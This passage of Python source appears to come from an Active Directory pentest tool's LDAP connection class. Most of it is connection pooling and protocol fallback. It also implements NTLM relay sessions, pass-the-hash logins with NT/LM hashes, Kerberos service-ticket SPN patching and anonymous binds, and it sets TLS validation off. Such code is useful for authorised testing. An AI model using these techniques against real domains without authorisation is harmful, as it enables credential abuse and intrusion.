				raise ConnectionSetupError(f"Failed to load certificate: {str(e)}")
		
		# auth method
		self.auth_method = ldap3.NTLM
		if self.use_simple_auth:
			self.auth_method = ldap3.SIMPLE
		elif self.do_certificate or self.use_kerberos:
			self.auth_method = ldap3.SASL

		# relay option
		self.relay = args.relay
		self.relay_host = args.relay_host
		self.relay_port = args.relay_port

		if is_valid_fqdn(args.ldap_address) and not self.use_kerberos:
			_ldap_address = host2ip(args.ldap_address, nameserver=self.nameserver, dns_timeout=5, use_system_ns = self.use_system_ns)
			if not _ldap_address:
				logging.error(f"Couldn't resolve {args.ldap_address}")
				raise ConnectionSetupError(f"Couldn't resolve {args.ldap_address}")
			self.targetIp = _ldap_address
			self.ldap_address = _ldap_address
			args.ldap_address = _ldap_address
		else:
			self.targetIp = args.ldap_address
			self.ldap_address = args.ldap_address

		if args.dc_ip:
			self.dc_ip = args.dc_ip
		else:
			self.dc_ip = self.targetIp
			args.dc_ip = self.dc_ip
	   
		self.kdcHost = self.dc_ip
		self.targetDomain = None
		self.flatname = None

		# if no protocol is specified, use ldaps
		if not self.use_ldap and not self.use_ldaps and not self.use_gc and not self.use_gc_ldaps and not self.use_adws:
			self.use_ldaps = True

		self.args = args
		self.obfuscation = ObfuscationSettings.from_args(args)
		self.ldap_session = None
		self.ldap_server = None

		self.rpc_conn = None
		self.wmi_conn = None
		self.dcom = None
		self.samr = None
		self.TGT = None
		self.TGS = None

		_hide_local_hostname()

		self.sign_and_seal_supported = hasattr(ldap3, 'SIGN') and hasattr(ldap3, 'ENCRYPT')
		self.channel_binding_supported = hasattr(ldap3, 'TLS_CHANNEL_BINDING')
		self.sign_and_seal = getattr(args, 'sign_and_seal', True)
		self.channel_binding = getattr(args, 'channel_binding', True)
		if self.sign_and_seal and not self.sign_and_seal_supported:
			logging.warning('Installed ldap3 does not support LDAP sign and seal')
		if self.channel_binding and not self.channel_binding_supported:
			logging.warning('Installed ldap3 does not support TLS channel binding')
		self.sign_and_seal_active = False
		self.channel_binding_active = False

	def switch_identity(self, domain, username, password='', lmhash='', nthash=''):
		if not isinstance(self.ldap_session, ldap3.Connection):
			raise ConnectionSetupError("Login-As is only supported on LDAP sessions")
		old_session = self.ldap_session
		tls = self._ldaps_tls() if old_session.server.ssl else None
		self.ldap_server, self.ldap_session = self.init_ldap_connection(old_session.server.host, tls, domain, username, password, lmhash, nthash, auth_method=ldap3.NTLM)
		try:
			old_session.unbind()
		except Exception:
			pass
		self.domain, self.username, self.password = domain, username, password
		self.auth_domain = domain
		self.lmhash, self.nthash, self.hashes = lmhash, nthash, f'{lmhash}:{nthash}' if nthash else None
		self.use_kerberos, self.do_certificate, self.auth_method = False, False, ldap3.NTLM
		self.auth_aes_key, self.TGT, self.TGS = None, None, None
		self._cached_whoami = None

	def add_domain_connection(self, domain):
		self._connection_pool.add_connection(self, domain, owns_connection=False)
		self._primary_domain_registered = True

	def get_domain_connection(self, domain):
		if not domain:
			return self
			
		domain = domain.lower()
		
		if domain == self.get_domain().lower():
			if self.is_connection_alive():
				try:
					self.add_domain_connection(domain)
					logging.debug(f"Added primary domain {domain} to pool")
				except Exception as e:
					logging.debug(f"Failed to add primary domain to pool: {str(e)}")
				return self
			else:
				logging.debug("Primary domain connection is dead, creating new one")
		
		def connection_factory():
			new_conn = CONNECTION(self.args, _is_child=True)
			new_conn.auth_domain = self._bind_domain()
			new_conn.username = self.username
			new_conn.password = self.password
			new_conn.lmhash = self.lmhash
			new_conn.nthash = self.nthash
			new_conn.auth_aes_key = self.auth_aes_key
			if hasattr(self, 'TGT') and self.TGT is not None:
				new_conn.TGT = self.TGT
			if hasattr(self, 'TGS') and self.TGS is not None:
				new_conn.TGS = self.TGS
			new_conn.use_kerberos = self.use_kerberos
			new_conn.obfuscation = self.obfuscation
			
			new_conn.update_temp_ldap_address(domain)
			
			for attempt in range(3):
				try:
					new_conn.ldap_server, new_conn.ldap_session = new_conn.init_ldap_session()
					if new_conn.is_connection_alive():
						break
				except Exception as e:
					if attempt == 2:
						raise
					logging.debug(f"Connection attempt {attempt+1} to {domain} failed: {str(e)}")
					time.sleep(1)
			
			if not new_conn.is_connection_alive():
				raise ConnectionError(f"Failed to establish working connection to domain {domain}")
			
			return new_conn
		
		# Use the connection pool instead of manual management
		try:
			connection = self._connection_pool.get_connection(domain, connection_factory)
			logging.debug(f"Retrieved connection for domain {domain} from pool")
			return connection
		except Exception as e:
			logging.warning(f"Failed to get connection for domain {domain}: {str(e)}")
			raise
	
	def maintain_connections(self):
		if hasattr(self._connection_pool, 'health_check'):
			dead_count = self._connection_pool.health_check()
			if dead_count > 0:
				logging.debug(f"Manual health check removed {dead_count} dead connections")
		else:
			logging.debug("Connection maintenance is handled automatically by the pool")

	def cleanup_domain_connections(self):
		self._connection_pool.shutdown()

	def get_all_connected_domains(self):
		domains = [self.get_domain()]
		domains.extend(self._connection_pool.get_all_domains())
		return domains

	def remove_domain_connection(self, domain):
		self._connection_pool.remove_connection(domain)

	def get_alt_server_info(self, read_server_info=False):
		_server = ldap3.Server(self.args.ldap_address, get_info=ldap3.ALL, connect_timeout=getattr(self.args, "ldap_timeout", 30))
		_connection = self._new_ldap3_connection(_server, receive_timeout=getattr(self.args, "ldap_timeout", 30))
		_connection.open(read_server_info=read_server_info)
		_connection.search(search_base='',
									search_filter='(objectClass=*)',
									search_scope=ldap3.BASE,
									attributes=['dnsHostName','defaultNamingContext', 'namingContexts', 'supportedCapabilities'],
									dereference_aliases=ldap3.DEREF_NEVER)
		return _connection.response[0]['attributes']

	def get_pool_stats(self):
		stats = {
			'timestamp': time.time(),
			'pools': {}
		}
		
		try:
			ldap_stats = self._connection_pool.get_pool_stats()
			ldap_stats['protocol'] = 'LDAP'
			stats['pools']['ldap'] = ldap_stats
		except Exception as e:
			logging.debug(f"Error getting LDAP pool stats: {str(e)}")
			stats['pools']['ldap'] = {
				'protocol': 'LDAP',
				'error': str(e),
				'total_connections': 0,
				'max_connections': 0,
				'failed_attempts': 0,
				'domains': {}
			}
		
		try:
			if hasattr(self, '_smb_pool'):
				smb_stats = self._smb_pool.get_pool_stats()
				stats['pools']['smb'] = smb_stats
			else:
				stats['pools']['smb'] = {
					'protocol': 'SMB',
					'status': 'not_initialized',
					'total_connections': 0,
					'max_connections': 0,
					'failed_attempts': 0,
					'hosts': {}
				}
		except Exception as e:
			logging.debug(f"Error getting SMB pool stats: {str(e)}")
			stats['pools']['smb'] = {
				'protocol': 'SMB',
				'error': str(e),
				'total_connections': 0,
				'max_connections': 0,
				'failed_attempts': 0,
				'hosts': {}
			}
		
		# Calculate combined totals
		stats['summary'] = {
			'total_connections': (
				stats['pools']['ldap'].get('total_connections', 0) + 
				stats['pools']['smb'].get('total_connections', 0)
			),
			'total_max_connections': (
				stats['pools']['ldap'].get('max_connections', 0) + 
				stats['pools']['smb'].get('max_connections', 0)
			),
			'total_failed_attempts': (
				stats['pools']['ldap'].get('failed_attempts', 0) + 
				stats['pools']['smb'].get('failed_attempts', 0)
			),
			'ldap_domains': len(stats['pools']['ldap'].get('domains', {})),
			'smb_hosts': len(stats['pools']['smb'].get('hosts', {})),
			'pool_utilization': {
				'ldap': (
					stats['pools']['ldap'].get('total_connections', 0) / 
					max(stats['pools']['ldap'].get('max_connections', 1), 1) * 100
				),
				'smb': (
					stats['pools']['smb'].get('total_connections', 0) / 
					max(stats['pools']['smb'].get('max_connections', 1), 1) * 100
				)
			}
		}
		
		return stats

	def get_server_info(self, raw=False):
		info = getattr(self.ldap_server, 'info', None)
		if info is None:
			return None
		if raw:
			return info
		return json.loads(info.to_json())

	def get_schema_info(self, raw=False):
		schema = getattr(self.ldap_server, 'schema', None)
		if schema is None:
			return None
		if raw:
			return schema
		return json.loads(schema.to_json())

	def refresh_domain(self):
		try:
			self.domain = dn2domain(self.ldap_server.info.other.get('defaultNamingContext')[0])
		except Exception:
			pass

	def set_flatname(self, flatname):
		self.flatname = flatname

	def get_flatname(self):
		return self.flatname

	def set_domain(self, domain):
		self.domain = domain.lower()

	def _bind_domain(self):
		auth_domain = getattr(self, 'auth_domain', None) or self.domain
		# Only the original connection can expand a short Kerberos realm for its children.
		if (self.use_kerberos and auth_domain and '.' not in auth_domain
				and not getattr(self, 'targetDomain', None) and self.domain and is_valid_fqdn(self.domain)):
			flatname = getattr(self, 'flatname', None) or self.domain.partition('.')[0]
			if auth_domain.casefold() == flatname.casefold():
				return self.domain
		return auth_domain

	def get_domain(self):
		info = self.get_server_info()
		if not info:
			if self.domain:
				return self.domain.lower()
			return None
		
		raw_info = info.get('raw', {})
		
		ldap_service_name = raw_info.get('ldapServiceName')
		if ldap_service_name and len(ldap_service_name) > 0:
			service_parts = ldap_service_name[0].split('@')
			if len(service_parts) > 1:
				domain = service_parts[1].lower()
				domain_parts = domain.split('.')
				if len(domain_parts) >= 2:
					return domain
		
		default_naming_context = raw_info.get('defaultNamingContext')
		if default_naming_context and len(default_naming_context) > 0:
			dn = default_naming_context[0]
			domain_parts = []
			for part in dn.split(','):
				if part.strip().upper().startswith('DC='):
					domain_parts.append(part.strip()[3:])
			if domain_parts:
				return '.'.join(domain_parts).lower()
		
		dns_hostname = raw_info.get('dnsHostName')
		if dns_hostname and len(dns_hostname) > 0:
			hostname_parts = dns_hostname[0].split('.')
			if len(hostname_parts) > 1:
				return '.'.join(hostname_parts[1:]).lower()
		
		if self.domain:
			return self.domain.lower()
		
		return None

	def set_targetDomain(self, domain):
		"""
		Set or reset the target domain for cross-domain operations.
		
		Args:
			domain: The target domain name or None to reset to primary domain
		"""
		self.targetDomain = domain
			
	def get_targetDomain(self):
		"""
		Get the current target domain if set for cross-domain operations.
		
		Returns:
			String: The target domain name or None if operating in primary domain
		"""
		return self.targetDomain

	def set_username(self, username):
		self.username = username

	def get_username(self):
		return self.username

	def set_password(self, password):
		self.password = password

	def get_password(self):
		return self.password

	def get_TGT(self):
		return self.TGT

	def set_TGT(self, TGT):
		self.TGT = TGT

	def get_TGS(self):
		return self.TGS

	def set_TGS(self, TGS):
		self.TGS = TGS

	def set_dc_ip(self, dc_ip):
		self.dc_ip = dc_ip

	def get_dc_ip(self):
		return self.dc_ip

	def set_ldap_address(self, ldap_address):
		self.ldap_address = ldap_address

	def get_ldap_address(self):
		return self.ldap_address

	def update_temp_ldap_address(self, server):
		ldap_address = ""
		if self.use_kerberos:
			if is_valid_fqdn(server):
				ldap_address = server
			else:
				logging.error("Kerberos authentication requires a valid FQDN, not an IP address.")
				return None
		
		if is_valid_fqdn(server):
			ldap_address = get_principal_dc_address(
				server, 
				self.nameserver, 
				use_system_ns=self.use_system_ns,
				resolve_ip=False if self.use_kerberos else True
			)
		elif is_ipaddress(server):
			ldap_address = server 
		else:
			logging.error("Invalid server address. Must be either an FQDN or IP address.")
			return None

		# Set the target domain and ldap address
		self.ldap_address = ldap_address
		self.targetDomain = server.lower()
		
		# Log the appropriate message based on whether we're in proxy mode
		if self.nameserver is None and not self.use_system_ns and is_valid_fqdn(ldap_address):
			logging.debug(f"Using proxy-compatible mode for {server} -> {ldap_address}")
		else:
			logging.debug(f"Updated LDAP address to {ldap_address} for domain {self.targetDomain}")

		return ldap_address

	def get_proto(self):
		return self.proto

	def set_proto(self, proto):
		self.use_ldaps = False
		self.use_ldap = False
		self.use_gc_ldaps = False
		self.use_gc = False
		self.use_adws = False

		if proto.lower() == "ldaps":
			self.use_ldaps = True
		elif proto.lower() == "ldap":
			self.use_ldap = True
		elif proto.lower() == "gc":
			self.use_gc = True
		elif proto.lower() == "gc_ldaps":
			self.use_gc_ldaps = True
		elif proto.lower() == "adws":
			self.use_adws = True
		else:
			raise ValueError(f"Invalid protocol: {proto}")

	def get_nameserver(self):
		if self.use_system_ns:
			return get_system_nameserver()
		return self.nameserver

	def set_nameserver(self, nameserver):
		self.nameserver = nameserver

	@session_locked
	def who_am_i(self):
		if hasattr(self, '_cached_whoami') and self._cached_whoami is not None:
			return self._cached_whoami
		try:
			whoami = self.ldap_session.extend.standard.who_am_i()
			if whoami:
				whoami = whoami.split(":")[-1]
		except Exception as e:
			whoami = f"{self.get_domain()}\\{self.get_username()}"
		self._cached_whoami = whoami if whoami else "ANONYMOUS"
		return self._cached_whoami

	def _extract_username_from_whoami(self):
		"""Safely extract username from LDAP who_am_i response."""
		try:
			whoami = self.ldap_session.extend.standard.who_am_i()
			if whoami and "\\" in whoami:
				return whoami.split("\\")[1]
			elif whoami and ":" in whoami:
				return whoami.split(":")[-1]
			return whoami or self.username
		except Exception:
			return self.username

	@session_locked
	def reset_connection(self, max_retries=3, fresh=False):
		"""
		Reset and reconnect the LDAP connection using exponential backoff strategy.
		First tries rebind(), then falls back to a full fresh connection if the
		socket/TLS state is corrupted (common with LDAPS).

		Args:
			max_retries (int): Maximum number of reconnection attempts
			fresh (bool): Replace the session without attempting a rebind.

		Returns:
			bool: True if reconnection successful, False otherwise
		"""
		if getattr(self, "_closing", False):
			return False
		lock = session_lock(self)
		if lock.owner is not None and lock.owner is not self:
			return lock.owner.reset_connection(max_retries=max_retries, fresh=fresh)
		if getattr(self, '_relayed_session', False):
			lock.interrupted = True
			logging.error('LDAP session cannot be reauthenticated; relay again')
			return False
		fresh = fresh or lock.interrupted
		lock.interrupted = True
		lock.recovering = True
		try:
			return self._reset_connection(max_retries, fresh)
		finally:
			lock.recovering = False

	def _reset_connection(self, max_retries, fresh):
		self._cached_whoami = None
		retry_count = 0
		success = False

		while retry_count < max_retries and not success:
			try:
				if retry_count > 0:
					backoff_time = (2 ** retry_count) + random.uniform(0, 1)
					logging.info(f"LDAP reconnection attempt {retry_count+1}/{max_retries} after {backoff_time:.2f} seconds")
					time.sleep(backoff_time)

				if (retry_count == 0 and not fresh
						and getattr(self.ldap_session, 'authentication', None) != ldap3.NTLM
						and getattr(self.ldap_session, 'sasl_mechanism', None) != ldap3.KERBEROS):
					# NTLM and Kerberos sessions need a fresh transport; ldap3's rebind would redo the bind natively.
					self.ldap_session.rebind()
				else:
					logging.debug("Creating fresh LDAP connection")
					try:
						if fresh:
							if isinstance(self.ldap_session, ldap3.Connection):
								self.ldap_session.strategy.close()
							else:
								self.ldap_session.close()
						else:
							self.ldap_session.unbind()
					except Exception:
						pass
					self.ldap_server, self.ldap_session = self.init_ldap_session()

				if self.is_connection_alive():
					if getattr(self, '_primary_domain_registered', False):
						self.add_domain_connection(self.get_domain())
					session_lock(self).interrupted = False
					logging.info("LDAP reconnection successful")
					success = True
				else:
					logging.warning("LDAP connection not functional after reconnection attempt")
					retry_count += 1

			except (ldap3.core.exceptions.LDAPSocketOpenError,
					ldap3.core.exceptions.LDAPSessionTerminatedByServerError,
					ldap3.core.exceptions.LDAPSocketSendError,
					ldap3.core.exceptions.LDAPSocketReceiveError,
					ldap3.core.exceptions.LDAPBindError) as e:
				logging.error(f"Reconnection error: {str(e)}")
				retry_count += 1
			except Exception as e:
				logging.error(f"Unexpected error during reconnection: {str(e)}")
				retry_count += 1

		if not success:
			logging.error("Maximum LDAP reconnection attempts reached")

		return success

	def close(self):
		if getattr(self, '_closing', False):
			return
		self._closing = True
		lock = session_lock(self)
		session = getattr(self, '_ldap_session', None)
		transport = getattr(session, 'socket', None)
		if transport is not None:
			try:
				transport.shutdown(socket.SHUT_RDWR)
			except OSError:
				pass
			finally:
				transport.close()
		if lock.acquire(timeout=1):
			try:
				if session is not None:
					try:
						if isinstance(session, ldap3.Connection):
							session.strategy.close()
						elif session.bound:
							session.unbind()
					except Exception:
						pass
				self._ldap_session = None
			finally:
				lock.release()
		else:
			logging.debug('LDAP shutdown stopped waiting for an active operation')

		self._connection_pool.shutdown()
		if hasattr(self, '_smb_pool'):
			self._smb_pool.shutdown()
		for path in getattr(self, '_temp_cert_files', []):
			try:
				os.unlink(path)
			except OSError:
				pass

		if hasattr(self, 'relay_instance') and self.relay_instance:
			try:
				self.relay_instance.shutdown()
				del self.relay_instance
			except Exception as e:
				logging.error(f"Error shutting down relay server: {str(e)}")

		if hasattr(self, 'rpc_conn') and self.rpc_conn:
			try:
				self.rpc_conn.disconnect()
			except Exception:
				pass

	@session_locked
	def init_ldap_session(self, ldap_address=None, use_ldap=False, use_gc_ldap=False, _retry_depth=0):
		if getattr(self, "_closing", False):
			raise ConnectionError("Connection is closing")
		self._cached_whoami = None
		if self.use_adws and self.use_simple_auth:
			raise ConnectionSetupError('SIMPLE authentication is not supported over ADWS. Use LDAP/LDAPS or NTLM/Kerberos')
		if _retry_depth > 3:
			raise ConnectionSetupError("Maximum LDAP session retry depth exceeded")
		if self.targetDomain and self.targetDomain != self.domain and self.kdcHost:
			self.kdcHost = None

		if use_ldap or use_gc_ldap:
			self.use_ldaps = False
			self.use_gc_ldaps = False

		if self.use_kerberos:
			try:
				if ldap_address and is_ipaddress(ldap_address):
					target = self.get_alt_server_info().get("dnsHostName")[0]
					if not target:
						target = get_machine_name(ldap_address)
					self.kdcHost = self.kdcHost or target
				elif self.ldap_address is not None and is_ipaddress(self.ldap_address):
					target = self.get_alt_server_info().get("dnsHostName")[0]
					if not target:
						target = get_machine_name(self.ldap_address)
					self.kdcHost = self.kdcHost or target
				else:
					target = self.ldap_address
				if not self.domain and target is not None and is_valid_fqdn(target):
					self.domain = ".".join(target.split(".")[1:]) if "." in target else target
				# Fill in missing parts of the client identity from the ccache.
				if self.no_pass and (not self.username or not self.auth_domain):
					try:
						from impacket.krb5.ccache import CCache
						ccache = CCache.loadFile(os.environ['KRB5CCNAME'])
						if not self.username and len(ccache.principal.components) > 0:
							self.username = ccache.principal.components[0]['data'].decode('utf-8')
							logging.debug(f"Username retrieved from CCache: {self.username}")
						if not self.auth_domain:
							self.auth_domain = ccache.principal.realm['data'].decode('utf-8')
					except Exception:
						pass
			except Exception as e:
				if self.args.stack_trace:
					raise e
				logging.debug("Performing reverse DNS lookup")
				target = ip2host(self.ldap_address, nameserver=self.nameserver, timeout=5)
				if not target:
					logging.warning(f"Failed to get computer hostname. The domain probably does not support NTLM authentication. Skipping...")
					target = self.ldap_address

			if not is_valid_fqdn(target):
				logging.error("Kerberos authentication requires FQDN instead of IP")
				raise ConnectionSetupError("Kerberos authentication requires FQDN instead of IP")
		else:
			if ldap_address:
				if is_valid_fqdn(ldap_address):
					target = host2ip(ldap_address, nameserver=self.nameserver, use_system_ns=self.use_system_ns)
				else:
					target = ldap_address
			elif self.ldap_address is not None:
				target = self.ldap_address
			else:
				target = self.domain
		
		if self.do_certificate:
			if self.use_adws:
				raise ConnectionSetupError("Certificate (--pfx) authentication is not supported over ADWS. Use LDAPS, LDAP, GC or GC-SSL")
			logging.debug("Using Schannel, trying to authenticate with provided certificate")

			try:
				key_file = tempfile.NamedTemporaryFile(delete=False)
				key_file.write(key_to_pem(self.key))
				key_file.close()
			except AttributeError as e:
				logging.error("Not a valid key file")
				raise ConnectionSetupError("Not a valid key file")

			try:
				cert_file = tempfile.NamedTemporaryFile(delete=False)
				cert_file.write(cert_to_pem(self.cert))
				cert_file.close()
			except AttributeError as e:
				logging.error(str(e))
				os.unlink(key_file.name)
				raise ConnectionSetupError(f"Not a valid certificate file: {str(e)}")

			self._temp_cert_files = [key_file.name, cert_file.name]
			logging.debug(f"Key File: {key_file.name}")
			logging.debug(f"Cert File: {cert_file.name}")
			tls = ldap3.Tls(
					local_private_key_file=key_file.name,
					local_certificate_file=cert_file.name,
					validate=ssl.CERT_NONE,
					version=ssl.PROTOCOL_TLS_CLIENT,
					ciphers="ALL:@SECLEVEL=0",
					ssl_options=[ssl.OP_ALL],
				)
			self.ldap_server, self.ldap_session = self.init_ldap_schannel_connection(target, tls)
			self.username = self._extract_username_from_whoami()
			self.domain = dn2domain(self.ldap_server.info.other["defaultNamingContext"][0])
			return self.ldap_server, self.ldap_session

		_anonymous = False
		if not self.username and not self.password and not self.nthash and not self.lmhash and not self.use_kerberos:
			if self.relay:
				target = f"ldaps://{self.ldap_address}" if self.use_ldaps else f"ldap://{self.ldap_address}"
				logging.info(f"[Relay] Targeting {target}")

				try:
					# Store the relay instance as a class attribute
					self.relay_instance = Relay(target, self.relay_host, self.relay_port, self.args)
					self.relay_instance.start()
				except PermissionError as e:
					if "Permission denied" in str(e):
						logging.error(f"[Relay] Permission denied when setting up relay server on port {self.relay_port}.")
						logging.error(f"[Relay] Try running with sudo or using a port above 1024 with --relay-port option.")
						raise ConnectionSetupError(f"Permission denied for relay server on port {self.relay_port}")
					else:
						# Re-raise any other permission errors
						raise

				self.ldap_session = self.relay_instance.get_ldap_session()
				self._relayed_session = True
				self._set_session_security_state()
				self.ldap_server = self.relay_instance.get_ldap_server()
				self.proto = self.relay_instance.get_scheme()

				# setting back to default
				self.relay = False
				self.username = self._extract_username_from_whoami()
				self.domain = dn2domain(self.ldap_server.info.other["defaultNamingContext"][0])
				return self.ldap_server, self.ldap_session
			else:
				logging.debug("No credentials supplied. Using ANONYMOUS access")
				_anonymous = True
		else:
			if self.relay:
				logging.warning("Credentials supplied with relay option. Ignoring relay flag...")

		def _bind(tls=None):
			if _anonymous:
				return self.init_ldap_anonymous(target, tls)
			auth_domain = self._bind_domain()
			if self.use_kerberos:
				return self.init_ldap_kerberos(target, tls, auth_domain, self.username, self.password, self.lmhash, self.nthash, self.auth_aes_key, self.kdcHost)
			return self.init_ldap_connection(target, tls, auth_domain, self.username, self.password, self.lmhash, self.nthash, auth_aes_key=self.auth_aes_key, auth_method=self.auth_method)

		if self.use_ldaps is True or self.use_gc_ldaps is True:
			try:
				self.ldap_server, self.ldap_session = _bind(self._ldaps_tls())

				# check if domain is empty
				if not self.domain or not is_valid_fqdn(self.domain):
					self.refresh_domain()
				self.username = self._extract_username_from_whoami()
				self.domain = dn2domain(self.ldap_server.info.other["defaultNamingContext"][0])
				return self.ldap_server, self.ldap_session
			except (ldap3.core.exceptions.LDAPSocketOpenError, ConnectionResetError):
				try:
					logging.debug('TLS handshake failed, retrying with legacy TLS 1.0')
					self.ldap_server, self.ldap_session = _bind(self._ldaps_tls(legacy=True))
					self.username = self._extract_username_from_whoami()
					self.domain = dn2domain(self.ldap_server.info.other["defaultNamingContext"][0])
					return self.ldap_server, self.ldap_session
				except Exception:
					if self.use_ldaps:
						logging.debug('Error bind to LDAPS, trying LDAP')
						self.set_proto("ldap")
					elif self.use_gc_ldaps:
						logging.debug('Error bind to GC ssl, trying GC')
						self.set_proto("gc")
					return self.init_ldap_session(_retry_depth=_retry_depth + 1)
		elif self.use_adws:
			self.ldap_server, self.ldap_session = self.init_adws_session()
			self._set_session_security_state()
			# Extract domain from server info if available (like LDAP path)
			try:
				server_domain = dn2domain(self.ldap_server.info.other["defaultNamingContext"][0])
				if server_domain:
					self.domain = server_domain
			except Exception:
				pass
			return self.ldap_server, self.ldap_session
		else:
			self.ldap_server, self.ldap_session = _bind()
			self.username = self._extract_username_from_whoami()
			self.domain = dn2domain(self.ldap_server.info.other["defaultNamingContext"][0])
			return self.ldap_server, self.ldap_session

	def init_adws_session(self):
		target = self.ldap_address
		# Kerberos needs FQDN for SPN construction; use resolved hostname when target is IP
		if self.use_kerberos and is_ipaddress(target):
			target = self.get_alt_server_info().get('dnsHostName', [target])[0]
		self.ldap_server, self.ldap_session = self.init_adws_connection(
			target, self._bind_domain(), self.username, self.password, self.lmhash, self.nthash,
			aesKey=self.auth_aes_key or '', kdcHost=self.kdcHost,
			use_kerberos=self.use_kerberos, no_pass=self.no_pass,
		)
		return self.ldap_server, self.ldap_session

	def init_ldap_anonymous(self, target, tls=None):
		ldap_server_kwargs = {
			"connect_timeout": getattr(self.args, "ldap_timeout", 30),
			"host": target,
			"get_info": ldap3.ALL,
			"tls": tls,
			"formatter": self._get_formatter()
		}

		proto, use_ssl, port = self._resolve_protocol(tls)
		if proto:
			self.proto = proto
			ldap_server_kwargs["use_ssl"] = use_ssl
			ldap_server_kwargs["port"] = port

		logging.debug(f"Connecting as ANONYMOUS to {ldap_server_kwargs['host']}, Port: {ldap_server_kwargs.get('port')}, SSL: {ldap_server_kwargs.get('use_ssl')}")
		self.ldap_server = ldap3.Server(**ldap_server_kwargs)
		self.ldap_session = self._new_ldap3_connection(self.ldap_server, receive_timeout=getattr(self.args, "ldap_timeout", 30))

		if not self.ldap_session.bind():
			logging.info(f"Error binding to {self.proto}")
			raise ConnectionSetupError(f"Error binding to {self.proto}")

		base_dn = self.ldap_server.info.other['defaultNamingContext'][0]
		self.domain = dn2domain(self.ldap_server.info.other['defaultNamingContext'][0])
		if not self.ldap_session.search(base_dn,'(objectclass=*)'):
			logging.warning(f"ANONYMOUS access not allowed for {self.domain}")
			logging.debug(self.ldap_server.info)
			raise ConnectionSetupError(f"ANONYMOUS access not allowed for {self.domain}")
		else:
			logging.info("Server allows ANONYMOUS access!")
			self._set_session_security_state()
			
			# check if domain is empty
			if not self.domain or not is_valid_fqdn(self.domain):
				self.domain = dn2domain(self.ldap_server.info.other.get('rootDomainNamingContext')[0])
				self.username = "ANONYMOUS"
			
			return self.ldap_server, self.ldap_session

	@staticmethod
	def _tgt_realm(tgt):
		from impacket.krb5.asn1 import AS_REP
		from pyasn1.codec.der import decoder
		from pyasn1.error import PyAsn1Error
		try:
			return str(decoder.decode(tgt['KDC_REP'], asn1Spec=AS_REP())[0]['crealm'])
		except (PyAsn1Error, KeyError, TypeError):
			return None

	def patch_spn(self, creds, principal):
		from impacket.krb5.ccache import Credential, CountedOctetString
		from impacket.krb5.types import Principal
		from impacket.krb5 import constants

		logging.debug(f'Patching principal to {principal}')

		from pyasn1.codec.der import decoder, encoder
		from impacket.krb5.asn1 import TGS_REP, Ticket

		# Code is ~~based on~~ stolen from https://github.com/SecureAuthCorp/impacket/pull/1256
		tgs = creds.toTGS(principal)
		decoded_st = decoder.decode(tgs['KDC_REP'], asn1Spec=TGS_REP())[0]
		decoded_st['ticket']['sname']['name-string'][0] = 'ldap'
		decoded_st['ticket']['sname']['name-string'][1] = self.ldap_address.lower()
		decoded_st['ticket']['realm'] = principal.rsplit('@', 1)[1]

		new_creds = Credential(data=creds.getData())
		new_creds.ticket = CountedOctetString()
		new_creds.ticket['data'] = encoder.encode(decoded_st['ticket'].clone(tagSet=Ticket.tagSet, cloneValueFlag=True))
		new_creds.ticket['length'] = len(new_creds.ticket['data'])
		new_creds['server'].fromPrincipal(Principal(principal, type=constants.PrincipalNameType.NT_PRINCIPAL.value))

		return new_creds

	def _kerberos_transport_address(self, target):
		address = getattr(self, 'ldap_address', None)
		if address and is_ipaddress(address):
			return address
		dc_ip = getattr(self, 'dc_ip', None)
		if address and target.casefold() == address.casefold() and dc_ip and is_ipaddress(dc_ip):
			return dc_ip
		nameserver = getattr(self, 'nameserver', None)
		if nameserver:
			return host2ip(target, nameserver=nameserver, use_system_ns=getattr(self, 'use_system_ns', False), no_prompt=True) or target
		return target

	def init_ldap_kerberos(self, target, tls=None, domain=None, username=None, password=None, lmhash=None, nthash=None, aesKey=None, kdcHost=None, sign_and_seal=None, channel_binding=None, _retry_depth=0):
		if _retry_depth > 3:
			raise ConnectionSetupError("Maximum Kerberos LDAP retry depth exceeded")
		from impacket.krb5.ccache import CCache
		from impacket.krb5.kerberosv5 import getKerberosTGT, getKerberosTGS
		from impacket.krb5.types import Principal
		from impacket.krb5 import constants
		ldap_server_kwargs = {
			"connect_timeout": getattr(self.args, "ldap_timeout", 30),
			"host": self._kerberos_transport_address(target),
			"get_info": ldap3.ALL,
			"use_ssl": True if self.use_gc_ldaps or self.use_ldaps else False,
			"tls": tls,
			"port": self.port,
			"formatter": self._get_formatter()
		}

		proto, use_ssl, port = self._resolve_protocol(tls)
		if proto:
			self.proto = proto
			ldap_server_kwargs["use_ssl"] = use_ssl
			ldap_server_kwargs["port"] = port

		ldap_server = ldap3.Server(**ldap_server_kwargs)

		kdc_domain = getattr(self, 'domain', None)
		# Before the first bind, use the requested domain if the DC resolved under it.
		# -Server can also be a hostname, which is not a realm.
		service_domain = getattr(self, 'targetDomain', None)
		if not service_domain or not target.lower().endswith(f'.{service_domain}'):
			service_domain = kdc_domain or domain
		ccache = None
		try:
			ccache_name = os.getenv('KRB5CCNAME')
			if not ccache_name:
				raise Exception("No KRB5CCNAME environment present.")

			ccache = CCache.loadFile(ccache_name)
			if domain is None or domain == '':
				domain = ccache.principal.realm['data'].decode('utf-8')
				service_domain = service_domain or domain
			if username is None or username == '':
				username = ccache.principal.components[0]['data'].decode('utf-8')

			krbtgt_principal = f'krbtgt/{domain.upper()}@{domain.upper()}'
			ldap_principal = f'ldap/{target.lower()}@{service_domain.upper()}'
			krbtgt_creds = ccache.getCredential(krbtgt_principal, anySPN=True)
			ldap_creds = ccache.getCredential(ldap_principal, anySPN=True)
			if krbtgt_creds is not None:
				self.TGT = krbtgt_creds.toTGT()
				logging.debug(f"Found TGT for {krbtgt_principal} in KRB5CCNAME, using as TGT")
			elif ldap_creds is not None:
				self.TGS = ldap_creds.toTGS(ldap_principal)
				logging.debug(f"Found TGS for {ldap_principal} in KRB5CCNAME, using as TGS")
			else:
				logging.debug("No TGT or TGS found in KRB5CCNAME")
		except FileNotFoundError as e:
			logging.error(str(e))
			ccache = None
		except Exception as e:
			ccache = None

		if ccache is None or self.TGS is None:
			if not self.TGT:
				if not username or not (password or nthash or lmhash or aesKey):
					raise Exception("No Credentials provided. Can't request TGT without credentials.")

				logging.debug(f'Requesting TGT for {username}@{domain.upper()}')

				if lmhash != '' or nthash != '':
					if len(lmhash) % 2:
						lmhash = '0' + lmhash
					if len(nthash) % 2:
						nthash = '0' + nthash
					try:
						lmhash = unhexlify(lmhash)
						nthash = unhexlify(nthash)
					except TypeError:
						pass

				userName = Principal(username, type=constants.PrincipalNameType.NT_PRINCIPAL.value)
